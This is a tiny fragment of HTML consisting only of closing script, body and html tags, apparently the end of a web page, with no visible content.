  </script>
</body>
</html>
